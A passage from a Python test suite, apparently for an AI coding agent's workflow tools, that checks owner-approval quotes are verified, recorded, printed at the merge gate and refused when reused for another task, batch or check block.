                self.assertNotIn("p | ", self.todo())

    def test_a6_a_removal_stores_its_words(self):
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "nothing on screen changes, skip the ui check",
                "--means", "leave out UI CHECK for t")
        rec = self.words()["t"]["skip"]["UI CHECK"]
        self.assertEqual(rec["quote"], "nothing on screen changes, skip the ui check")
        self.assertEqual(rec["means"], "leave out UI CHECK for t")
        self.assertEqual(rec["typed"], "2026-11-26 08:40")

    def test_a6_the_words_end_with_the_task(self):
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "skip the ui check",
                "--means", "leave out UI CHECK for t")
        self.ok("todo", "done", "t", "--work", "5", "--type", "script", "--lane", "fast")
        self.assertNotIn("t", self.words())

    def test_a7_owner_sign_holds_the_means_and_the_question(self):
        q = "2. Sign the new roles of t? A. yes B. no"
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "2A", "--question", q,
                "--means", "sign the new roles of t")
        last = self.state().strip().splitlines()[-1]
        self.assertIn('owner order verified: 2A | means: sign the new roles of t | question: %s | typed: 2026-11-26 08:40 | ' % q,
                      last)
        r = self.af("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes sign it")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("--means", r.stdout + r.stderr)


@only_own
class TestApprovalPrinted(ApprovalCase):
    """Section 53 A8: the gate prints every stored pair, so he always sees which words were taken as his yes."""

    def all_pass(self, task="t"):
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", task, b, "pass", "--by", "tm", "--evidence", OKF)
        self.ok("check", task, "PR REVIEW", "pass", "--by", task + " Review", "--evidence", "read it")

    def test_a8_the_gate_prints_the_removal_and_the_sign(self):
        self.ok("todo", "checks", "t", "UI CHECK,OWNER SIGN")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "1A", "--question",
                "1. Run the UI CHECK for t? A. no, leave it out B. yes", "--means", "leave out UI CHECK for t")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes, the new roles are fine",
                "--means", "sign the new roles of t")
        self.all_pass()
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        lines = r.stdout.splitlines()
        skip = 'OWNER WORDS skip UI CHECK: "1A" (typed 2026-11-26 08:40) read as: leave out UI CHECK for t' \
               ' | question: "1. Run the UI CHECK for t? A. no, leave it out B. yes"'
        sign = 'OWNER WORDS OWNER SIGN: "yes, the new roles are fine" (typed 2026-11-26 08:40) read as: sign the new roles of t'
        self.assertIn(skip, lines)
        self.assertIn(sign, lines)
        gate = next(i for i, l in enumerate(lines) if l.startswith("GATE "))
        self.assertLess(lines.index(skip), gate)
        self.assertLess(lines.index(sign), gate)

    def test_a8_printed_on_a_refusal_too(self):
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "skip the ui check for t",
                "--means", "leave out UI CHECK for t")
        r = self.gate()      # nothing passed yet
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn('OWNER WORDS skip UI CHECK: "skip the ui check for t" (typed 2026-11-26 08:40) read as: '
                      'leave out UI CHECK for t', r.stdout.splitlines())

    def test_a8_a_task_with_no_words_prints_none(self):
        self.all_pass()
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("OWNER WORDS", r.stdout)

    def test_a7_the_gate_believes_the_stored_sign_without_the_transcript(self):
        # transcript-retention: filed with its quote, typed minute and question; the gate does not read the chat again
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "3A", "--question",
                "3. Sign t? A. yes B. no", "--means", "sign t")
        self.all_pass()
        before = len(self.calls())
        self.assertEqual(self.gate().returncode, 0)
        self.assertEqual(len(self.calls()), before)

    def test_a7_an_old_sign_line_without_means_is_not_accepted(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.all_pass()
        head, opened = self.at_now()
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t OWNER SIGN: pass | by owner | at %s | owner order verified: yes merge it | %s\n" % (head, opened))
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("OWNER SIGN: pass not verified, not accepted", r.stdout.splitlines())


# ---------------------------------------------------------------- FIX ORDER 1 (TELL cdacc0c5) R2, R3

def sender_repo(base, name="sender-repo", mark="agent_main.lock"):
    """A git repo with a main manager lock (or the closed mark of one): what a relay comes from (FIX ORDER 2 S3)."""
    path = os.path.join(base, name)
    os.makedirs(path)
    subprocess.run(["git", "init", "-q", path], check=True)
    if mark:
        with open(os.path.join(path, ".git", mark), "w") as fh:
            fh.write("4242 2026-11-26 08:00 s1 term_m\n")
    return path


@only_own
class TestTodoTarget(ApprovalCase):
    """R2: a yes that comes after the task was added: `todo target <task> production` keeps the task instance."""

    def target(self, *extra):
        return self.af("todo", "target", "t", "production", *extra)

    def test_r2_the_line_keeps_its_instance(self):
        self.ok("todo", "stage", "t", "workers")
        self.ok("check", "t", "BUILD", "pass", "--by", "tm", "--evidence", OKF)
        before = self.fields("t")
        r = self.target("--owner-quote", "the footer one can go live", "--means", "publish t (the footer fix) to production")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        after = self.fields("t")
        self.assertEqual([f for f in after if not f.startswith("target ")], [f for f in before if not f.startswith("target ")])
        self.assertIn("target production", after)
        rec = self.words()["t"]["publish"]
        self.assertEqual((rec["quote"], rec["means"]), ("the footer one can go live", "publish t (the footer fix) to production"))

    def test_r2_a_working_target_becomes_production(self):
        self.ok("todo", "add", "w", "small", "the footer", "10", "--target", "working")
        self.ok("todo", "target", "w", "production", "--owner-quote", "the footer one can go live",
                "--means", "publish w to production")
        f = self.fields("w")
        self.assertIn("target production", f)
        self.assertNotIn("target working", f)

    def test_r2_the_check_lines_still_count(self):
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            self.ok("check", "t", b, "pass", "--by", "tm", "--evidence", OKF)
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Review", "--evidence", "read it")
        self.ok("todo", "target", "t", "production", "--owner-quote", "2. need to publish direct after done",
                "--means", "publish task 2 (t) to production")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertIn('OWNER WORDS publish: "2. need to publish direct after done" (typed 2026-11-26 08:40) read as: '
                      'publish task 2 (t) to production', r.stdout.splitlines())

    def test_s1_it_prints_the_next_step(self):
        # FIX ORDER 2 S1: no rebase; a new fast-lane deputy cherry-picks the task's own commits onto a new branch
        r = self.target("--owner-quote", "the footer one can go live", "--means", "publish t to production")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        nxt = [l for l in r.stdout.splitlines() if l.startswith("next: ")]
        self.assertEqual(len(nxt), 1, r.stdout)
        for word in ("new fast-lane deputy", "cherry-pick", "every planned block", "agent-promote.sh --task t --branch"):
            with self.subTest(word=word):
                self.assertIn(word, nxt[0])

    def test_r2_refusals_change_nothing(self):
        before = self.todo()
        for args in (("todo", "target", "t", "production", "--owner-quote", "the footer one can go live"),   # no --means
                     ("todo", "target", "nope", "production", "--owner-quote", "x can go live", "--means", "publish x"),
                     ("todo", "target", "t", "staging", "--owner-quote", "the footer one can go live", "--means", "m"),
                     ("todo", "target", "t", "production")):
            with self.subTest(args=args):
                r = self.af(*args)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho 'not found'\nexit 1\n")
        r = self.target("--owner-quote", "the footer one can go live", "--means", "publish t to production")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(self.todo(), before)
        self.assertNotIn("t", self.words())


@only_own
class TestApprovalReuse(ApprovalCase):
    """approval-verify A1-A5 (requirements/approval-verify.md): one verified quote, one action."""

    YES = "the footer one can go live"

    def claims(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        if not os.path.exists(path):
            return {}
        with open(path) as fh:
            return json.load(fh)

    def target(self, task="t", means="publish t to production", quote=None):
        return self.af("todo", "target", task, "production", "--owner-quote", quote or self.YES, "--means", means)

    def refused_reuse(self, r, command, task, means):
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertIn("already used for %s on %s (means: %s)" % (command, task, means), r.stderr)
        self.assertIn("typed 2026-11-26 08:40", r.stderr)

    def test_a1_the_first_use_is_recorded(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        (key, rec), = self.claims().items()
        self.assertIn(self.YES, key)         # a verify that prints no prompt id: the quote and typed minute stand in
        self.assertEqual((rec["command"], rec["task"], rec["means"]), ("todo target", "t", "publish t to production"))

    def test_a2_the_same_task_and_means_again_is_allowed(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish  t to   production")
        self.assertEqual(len(self.claims()), 1)

    def test_a3_another_task_is_refused_and_names_the_first_use(self):
        self.ok("todo", "add", "u", "small", "another", "10")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        before = self.todo()
        r = self.af("todo", "target", "u", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        self.refused_reuse(r, "todo target", "t", "publish t to production")
        self.assertEqual(self.todo(), before)
        self.assertNotIn("u", self.words())

    def test_scope_same_task_another_command_and_means_passes(self):
        # approval-scope rule 2: todo add, todo target, a retry, a fix round: one yes for the one task
        self.ok("todo", "add", "t2", "small", "x", "10", "--target", "production", "--owner-quote", self.YES, "--means", "publish t2")
        self.ok("todo", "target", "t2", "production", "--owner-quote", self.YES, "--means", "publish t2 and the fix to production")
        self.ok("todo", "target", "t2", "production", "--owner-quote", self.YES, "--means", "retry of t2")
        self.assertEqual(len(self.claims()), 1)
        (rec,) = self.claims().values()
        self.assertEqual(len(rec["claims"]), 3)

    def test_scope_publish_with_no_task_names_the_task_in_means(self):
        import agent_checks as c
        import agent_owner_order as oo
        held = [{"command": "todo add", "task": "t", "means": "publish t", "block": ""}]
        def val(means):
            return {"command": "promote", "task": "-", "means": means, "block": ""}
        self.assertTrue(c._scope_ok(oo.normalise, held, val("publish t to production"), "promote", ""))
        self.assertFalse(c._scope_ok(oo.normalise, held, val("publish tt to production"), "promote", ""))
        prod = [{"command": "todo add", "task": "production", "means": "publish production", "block": ""}]
        self.assertFalse(c._scope_ok(oo.normalise, prod, val("publish 0.69.0 to production"), "promote", ""))
        self.assertTrue(c._scope_ok(oo.normalise, prod, val("publish production and more"), "promote", ""))
        self.assertFalse(c._scope_ok(oo.normalise, [{"command": "model ok", "task": "-", "means": "m", "block": ""}],
                                     {"command": "model ok", "task": "-", "means": "n", "block": ""}, "model ok", ""))

    def test_scope_another_task_without_a_batch_is_refused(self):
        self.ok("todo", "add", "u", "small", "another", "10")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t")
        r = self.af("todo", "target", "u", "production", "--owner-quote", self.YES, "--means", "publish t")
        self.refused_reuse(r, "todo target", "t", "publish t")

    def test_scope_the_same_batch_across_tasks_passes(self):
        self.ok("todo", "add", "t1", "small", "x", "10", "--batch", "b68", "--target", "production",
                "--owner-quote", self.YES, "--means", "publish batch b68")
        self.ok("todo", "add", "t2", "small", "y", "10", "--batch", "b68", "--target", "production",
                "--owner-quote", self.YES, "--means", "publish batch b68")
        self.ok("todo", "add", "t3", "small", "z", "10", "--batch", "b68")
        self.ok("todo", "target", "t3", "production", "--owner-quote", self.YES, "--means", "publish batch b68")   # the line's batch

    def test_scope_an_earlier_claim_without_a_batch_is_a_plain_refusal(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t")
        r = self.af("todo", "add", "t2", "small", "y", "10", "--batch", "b68", "--target", "production",
                    "--owner-quote", self.YES, "--means", "publish t")
        self.refused_reuse(r, "todo target", "t", "publish t")
        self.assertNotIn("Traceback", r.stderr)

    def test_scope_todo_target_batch_must_match_the_line_or_is_written_to_it(self):
        self.ok("todo", "add", "t3", "small", "x", "10", "--batch", "b68")
        r = self.af("todo", "target", "t3", "production", "--batch", "b69", "--owner-quote", self.YES, "--means", "publish t3")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("not the batch of the todo line", r.stderr)
        self.assertEqual(self.claims(), {})
        self.ok("todo", "target", "t3", "production", "--batch", "b68", "--owner-quote", self.YES, "--means", "publish t3")
        self.ok("todo", "add", "t4", "small", "x", "10")
        self.ok("todo", "target", "t4", "production", "--batch", "b68", "--owner-quote", self.YES, "--means", "publish t4")
        self.assertIn("batch b68", self.fields("t4"))

    def test_scope_a_different_batch_is_refused(self):
        self.ok("todo", "add", "t1", "small", "x", "10", "--batch", "b68", "--target", "production",
                "--owner-quote", self.YES, "--means", "publish batch b68")
        r = self.af("todo", "add", "t2", "small", "y", "10", "--batch", "b69", "--target", "production",
                    "--owner-quote", self.YES, "--means", "publish batch b68")
        self.refused_reuse(r, "todo add", "t1", "publish batch b68")

    def test_scope_a_block_removal_stays_per_block(self):
        self.ok("todo", "checks", "t", "UI CHECK,DATA CHECK")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t")
        r = self.af("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", self.YES, "--means", "leave out UI CHECK")
        self.refused_reuse(r, "todo target", "t", "publish t")


    def test_a3_a_different_prompt_time_or_quote_is_another_key(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        self.ok("todo", "add", "u", "small", "another", "10")
        self.ok("todo", "target", "u", "production", "--owner-quote", "the other one can go live too",
                "--means", "publish u to production")
        self.assertEqual(len(self.claims()), 2)

    def test_a4_every_first_use_command_refuses_a_reuse(self):
        self.ok("todo", "add", "u", "small", "another", "10")
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        for args in (("check", "u", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", self.YES, "--means", "merge u"),
                     ("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", self.YES, "--means", "leave out UI CHECK"),
                     ("todo", "add", "v", "small", "x", "10", "--target", "production", "--owner-quote", self.YES,
                      "--means", "publish v")):
            with self.subTest(args=args):
                before = (self.todo(), self.state())
                r = self.af(*args)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertIn("already used for todo target on t", r.stderr)
                self.assertEqual((self.todo(), self.state()), before)

    def test_a4_owner_sign_same_task_same_means_twice_and_the_gate_does_not_claim(self):
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", self.YES, "--means", "merge t")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", self.YES, "--means", "merge t")
        self.assertEqual(len(self.claims()), 1)
        self.gate()
        self.gate()
        self.assertEqual(len(self.claims()), 1)
        (rec,) = self.claims().values()
        self.assertEqual((rec["command"], rec["task"], rec["means"]), ("check OWNER SIGN", "t", "merge t"))

    def test_a3_a_refused_verify_claims_nothing(self):
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho 'not found'\nexit 1\n")
        self.assertEqual(self.target().returncode, 1)
        self.assertEqual(self.claims(), {})

    def test_a1_a_verify_without_a_typed_minute_still_claims(self):
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("todo", "add", "u", "small", "another", "10")
        self.ok("todo", "target", "t", "production", "--owner-quote", self.YES, "--means", "publish t to production")
        r = self.af("todo", "target", "u", "production", "--owner-quote", self.YES, "--means", "publish u to production")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo target on t", r.stderr)


@only_own
class TestApprovalPromptKey(ApprovalCase):
    """approval-verify fix order 1-3: the claim is keyed by the prompt record (+ the question), not the quote."""

    Q1 = "1. Publish the footer fix straight to production? A. yes B. wait"
    Q2 = "2. Publish the header fix straight to production? A. yes B. wait"

    def stub(self, pid="p1"):
        idf = os.path.join(self.repo.base, "prompt.id")
        with open(idf, "w") as fh:
            fh.write(pid)
        self.repo.write_bin_script("agent-owner-order.sh",
            "#!/usr/bin/env bash\necho 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
            "echo 'match: \"x\"'\nprev=; for a in \"$@\"; do [ \"$prev\" = --question ] && q=\"$a\"; prev=\"$a\"; done\n"
            "for a in \"$@\"; do [ \"$a\" = --with-id ] && echo \"prompt: $(cat %s)\" && [ -n \"$q\" ] && echo \"canonical: $q\"; done\nexit 0\n" % idf)

    def claims(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        if not os.path.exists(path):
            return {}
        with open(path) as fh:
            return json.load(fh)

    def setUp(self):
        super().setUp()
        self.stub()
        self.ok("todo", "add", "u", "small", "another", "10")

    def target(self, task, quote="1A 2A", question=None, means=None):
        args = ["todo", "target", task, "production", "--owner-quote", quote, "--means", means or "publish %s" % task]
        if question:
            args += ["--question", question]
        return self.af(*args)

    def test_two_numbered_questions_of_one_prompt_are_two_passes(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "1A 2A", "--question", self.Q1, "--means", "publish t")
        self.ok("todo", "target", "u", "production", "--owner-quote", "1A 2A", "--question", self.Q2, "--means", "publish u")
        self.assertEqual(len(self.claims()), 2)

    def stub_item(self, n, text):
        """verify with no --question found item N itself (owner-order-multi): it prints canonical + item."""
        self.repo.write_bin_script("agent-owner-order.sh",
            "#!/usr/bin/env bash\necho 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
            "echo 'match: \"2. ok\"'\necho 'prompt: p1'\necho 'canonical: %s'\necho 'item: %s'\nexit 0\n" % (text, n))

    def test_owner_order_multi_no_question_claims_the_item_and_stores_its_text(self):
        self.stub_item("2", self.Q2)
        self.ok("todo", "target", "t", "production", "--owner-quote", "2. ok", "--means", "publish t")
        self.assertEqual(self.words()["t"]["publish"]["question"], self.Q2)
        self.assertEqual(list(self.claims()), ["record p1\nitem 2"])
        r = self.target("u", quote="2. ok")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo target on t", r.stderr)
        self.stub_item("3", "3. Another? A. yes B. no")
        self.ok("todo", "target", "u", "production", "--owner-quote", "3. A", "--means", "publish u")
        self.assertEqual(len(self.claims()), 2)

    def test_the_same_question_for_another_task_is_refused(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "1A 2A", "--question", self.Q1, "--means", "publish t")
        r = self.target("u", question=self.Q1)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo target on t", r.stderr)

    def test_a_substring_of_a_used_prompt_for_another_task_needs_a_new_question(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "publish the footer one and the header one",
                "--means", "publish t")
        r = self.target("u", quote="the header one")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo target on t", r.stderr)

    def test_the_question_is_compared_normalised(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "1A 2A", "--question", self.Q1, "--means", "publish t")
        r = self.target("u", question="  " + self.Q1.replace(" ", "   ") + " ")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)

    def test_another_prompt_is_another_key(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "the footer one can go live", "--means", "publish t")
        self.stub("p2")
        self.ok("todo", "target", "u", "production", "--owner-quote", "the footer one can go live", "--means", "publish u")
        self.assertEqual(len(self.claims()), 2)

    def test_a_second_remove_of_another_block_with_the_same_prompt_is_refused(self):
        self.ok("todo", "checks", "t", "UI CHECK,DATA CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "leave both out", "--means", "leave out a block of t")
        before = self.todo()
        r = self.af("todo", "checks", "t", "--remove", "DATA CHECK", "--owner-quote", "leave both out",
                    "--means", "leave out a block of t")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo checks on t", r.stderr)
        self.assertEqual(self.todo(), before)
        again = self.af("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "leave both out",
                        "--means", "leave out a block of t")
        self.assertEqual(again.returncode, 0, again.stdout + again.stderr)          # the same block again: allowed

    def test_the_claim_text_is_nfc_normalised(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "1A 2A", "--question", "caf\u00e9 ok? 1", "--means", "publish t")
        r = self.target("u", question="cafe\u0301 ok? 1")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)

    def test_a_late_refusal_burns_no_claim(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        r = self.af("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge", "--means", "merge t",
                    "--commit", "deadbeefdead")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(self.claims(), {})
        self.ok("check", "u", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge", "--means", "merge u")

    # sign-with-block (owner "1a", 2026-12-01): one prompt whose question names DATA CHECK and OWNER SIGN covers both
    QB = "1. Skip DATA CHECK and sign OWNER SIGN for t? A. yes B. wait"

    def remove_dc(self, task="t", question=None, quote="ok"):
        args = ["todo", "checks", task, "--remove", "DATA CHECK", "--owner-quote", quote, "--means", "leave out DATA CHECK of " + task]
        return self.af(*(args + (["--question", question] if question else [])))

    def sign(self, task="t", question=None, quote="ok"):
        args = ["check", task, "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", quote, "--means", "merge " + task]
        return self.af(*(args + (["--question", question] if question else [])))

    def test_block_pair_removal_then_sign(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)
        r = self.sign(question=self.QB)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(len(self.claims()), 1)

    def test_block_pair_sign_then_removal(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.sign(question=self.QB).returncode, 0)
        r = self.remove_dc(question=self.QB)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_block_pair_question_with_one_block_covers_one(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        q = "1. Skip DATA CHECK for t? A. yes B. wait"
        self.assertEqual(self.remove_dc(question=q).returncode, 0)
        r = self.sign(question=q)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo checks on t", r.stderr)

    def test_block_pair_other_task_is_refused(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)
        r = self.sign(task="u", question=self.QB)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used", r.stderr)

    def test_block_pair_third_action_is_refused(self):
        self.ok("todo", "checks", "t", "DATA CHECK,UI CHECK")
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)
        self.assertEqual(self.sign(question=self.QB).returncode, 0)
        r = self.af("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "ok", "--means", "x", "--question", self.QB)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("must name the block", r.stderr)
        r = self.af("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.QB)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)

    # owner-yes-multiblock: one yes whose question names several blocks removes each named block, one call per block
    QM = "1. Remove FLOW CHECK and UI CHECK for t? A. yes B. wait"

    def remove(self, block, task="t", question=None, quote="ok"):
        args = ["todo", "checks", task, "--remove", block, "--owner-quote", quote, "--means", "leave out %s of %s" % (block, task)]
        return self.af(*(args + (["--question", question] if question else [])))

    def test_multi_block_one_yes_removes_both_named_blocks(self):
        self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK")
        r = self.remove("FLOW CHECK", question=self.QM)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        r = self.remove("UI CHECK", question=self.QM)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("removed FLOW CHECK", self.todo())
        self.assertIn("removed UI CHECK", self.todo())

    def test_multi_block_a_third_block_not_named_is_refused(self):
        self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK,DATA CHECK")
        self.assertEqual(self.remove("FLOW CHECK", question=self.QM).returncode, 0)
        self.assertEqual(self.remove("UI CHECK", question=self.QM).returncode, 0)
        r = self.remove("DATA CHECK", question=self.QM)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("must name the block", r.stderr)

    def test_multi_block_a_second_block_not_named_is_refused(self):
        self.ok("todo", "checks", "t", "FLOW CHECK,DATA CHECK")
        self.assertEqual(self.remove("FLOW CHECK", question=self.QM).returncode, 0)
        r = self.remove("DATA CHECK", question=self.QM)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("must name the block", r.stderr)

    def test_multi_block_a_keep_or_question_word_needs_its_own_yes(self):
        # core review: a keep/negation/question word in the item turns the multi-block path off
        for q in ("1. Remove FLOW CHECK but keep UI CHECK? A. yes",
                  "1. Do we need UI CHECK? Remove FLOW CHECK. A. yes",
                  "1. Remove FLOW CHECK and UI CHECK, not DATA CHECK? A. yes"):
            with self.subTest(q=q):
                self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK")
                self.assertEqual(self.remove("FLOW CHECK", question=q, quote="ok" + str(len(q))).returncode, 0)
                r = self.remove("UI CHECK", question=q, quote="ok" + str(len(q)))
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertIn("already used", r.stderr)

    def test_first_removal_needs_the_question_to_name_the_block(self):
        # owner 2026-12-22 ("1. ok"): the first removal under a yes is refused when its question does not name the block
        self.ok("todo", "checks", "t", "DB CHECK,UI CHECK")
        r = self.remove("DB CHECK", question="1. Skip the UI CHECK for t? A. yes B. wait")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("question must name the block", r.stderr)
        self.assertNotIn("removed DB CHECK", self.todo())
        r = self.remove("DB CHECK", question="1. Remove DB CHECK (the db dry run) for t? A. yes B. wait")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("removed DB CHECK", self.todo())

    LEAKS = ("1. Don\u2019t remove FLOW CHECK; UI CHECK? A. yes",
             "1. Remove FLOW CHECK. UI CHECK stays? A. yes",
             "1. Remove only FLOW CHECK, leave UI CHECK? A. yes",
             "1. \u53bb\u6389 FLOW CHECK\uff0cUI CHECK \u7559\u7740\uff1fA. \u597d",
             "1. Remove FLOW CHECK, UI CHECK runs anyway? A. yes",
             "1. Remove FLOW CHECK and UI CHECK? A. only FLOW CHECK B. both C. wait",
             "1. Remove FLOW CHECK and UI CHECK? A) yes, but keep UI CHECK B) wait",
             "1. Remove FLOW CHECK and UI CHECK D. keep UI CHECK")

    def test_multi_block_allow_list_refuses_the_leaking_questions(self):
        for q in self.LEAKS:
            with self.subTest(q=q):
                self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK")
                self.assertEqual(self.remove("FLOW CHECK", question=q, quote="ok").returncode, 0)
                r = self.remove("UI CHECK", question=q, quote="ok")
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertIn("already used", r.stderr)

    def test_multi_block_allow_list_accepts_a_plain_list_in_either_language(self):
        for q in ("1. Remove FLOW CHECK and UI CHECK? A. yes B. no, run them",
                  "1. \u53bb\u6389 FLOW CHECK \u548c UI CHECK\uff1fA. \u597d"):
            with self.subTest(q=q):
                self.ok("todo", "checks", "t", "FLOW CHECK,UI CHECK")
                self.assertEqual(self.remove("FLOW CHECK", question=q, quote="ok").returncode, 0)
                r = self.remove("UI CHECK", question=q, quote="ok")
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_multi_block_pr_review_and_owner_sign_stay_refused(self):
        q = "1. Remove FLOW CHECK, PR REVIEW and OWNER SIGN for t? A. yes B. wait"
        self.ok("todo", "checks", "t", "FLOW CHECK")
        self.assertEqual(self.remove("FLOW CHECK", question=q).returncode, 0)
        for b in ("PR REVIEW", "OWNER SIGN"):
            r = self.remove(b, question=q)
            self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
            self.assertIn("never removed", r.stderr)

    def test_multi_block_another_task_is_refused(self):
        self.ok("todo", "checks", "t", "FLOW CHECK")
        self.assertEqual(self.remove("FLOW CHECK", question=self.QM).returncode, 0)
        r = self.remove("UI CHECK", task="u", question=self.QM)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used", r.stderr)

    def test_multi_block_the_yes_does_not_cover_a_publish(self):
        self.ok("todo", "checks", "t", "FLOW CHECK")
        self.assertEqual(self.remove("FLOW CHECK", question=self.QM).returncode, 0)
        r = self.af("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.QM)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used", r.stderr)

    def test_block_pair_old_file_with_single_dict_is_still_read(self):
